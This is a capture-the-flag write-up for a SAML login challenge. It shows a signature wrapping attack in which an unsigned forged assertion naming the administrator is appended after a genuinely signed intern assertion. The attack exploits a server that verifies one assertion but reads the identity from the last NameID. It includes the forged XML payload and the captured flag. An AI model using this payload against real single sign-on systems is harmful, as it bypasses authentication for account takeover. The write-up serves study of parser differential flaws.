# sso-gateway Writeup

*web: medium*

## 1. Initial Recon

a SAML relying party. the handout has one genuine, correctly signed assertion for `intern@paperdesk.local` (`valid_response.b64`). goal: arrive as administrator.

decoded the handout:

![sso-gateway sign in](screenshots/01-signin.png)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" Version="2.0">
  <saml:Assertion ID="a1" ...>
    <saml:Issuer>https://idp.paperdesk.local/</saml:Issuer>
    <saml:Subject><saml:NameID>intern@paperdesk.local</saml:NameID>...</saml:Subject>
  </saml:Assertion>
  <Signature xmlns="http://www.w3.org/2000/09/xmldsig#">
    <Reference URI="#a1"/>
    <DigestValue>474f848d...</DigestValue>
    <SignatureValue>fd249975...</SignatureValue>
  </Signature>
</samlp:Response>
```

## 2. How the Server Verifies It

the server uses two different parsers for two jobs:

- `verify()`: parses the xml properly, finds the first Signature, resolves Reference `URI="#a1"`, hashes exactly that element and checks the digest, then hmac checks SignatureValue.
- `identity()`: just a regex over the raw xml, finds every NameID and takes the LAST one.

so the signature and the identity don't have to be about the same assertion. if we keep the signed `a1` assertion untouched and add a second assertion with an admin NameID after it, `verify()` still hashes `a1` and the signature stays valid, but `identity()` reads the last NameID = `admin@paperdesk.local`.

## 3. Crafting the XSW

took the original response xml and inserted a forged assertion right before `</samlp:Response>` (so after the signed assertion and the signature):

```xml
<saml:Assertion ID="evil" IssueInstant="2026-11-04T09:12:00Z" Version="2.0">
  <saml:Issuer>https://idp.paperdesk.local/</saml:Issuer>
  <saml:Subject><saml:NameID>admin@paperdesk.local</saml:NameID>
  <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"/></saml:Subject>
</saml:Assertion>
```

base64 the whole thing (no line breaks) and pasted it into the SAMLResponse box at `http://localhost:8111/` and hit Continue.

the page came back:

![signed in as admin](screenshots/02-admin-flag.png)

```
Signed in as admin
administrator · paperdesk tenant
Assertion verified.
Tenant secret
rectf26{p4rs3r_d1ff3r3nt14l_15_4n_4uth_byp4ss}
```

signature was genuine the whole time, it just covered the wrong assertion.

```
rectf26{p4rs3r_d1ff3r3nt14l_15_4n_4uth_byp4ss}
```
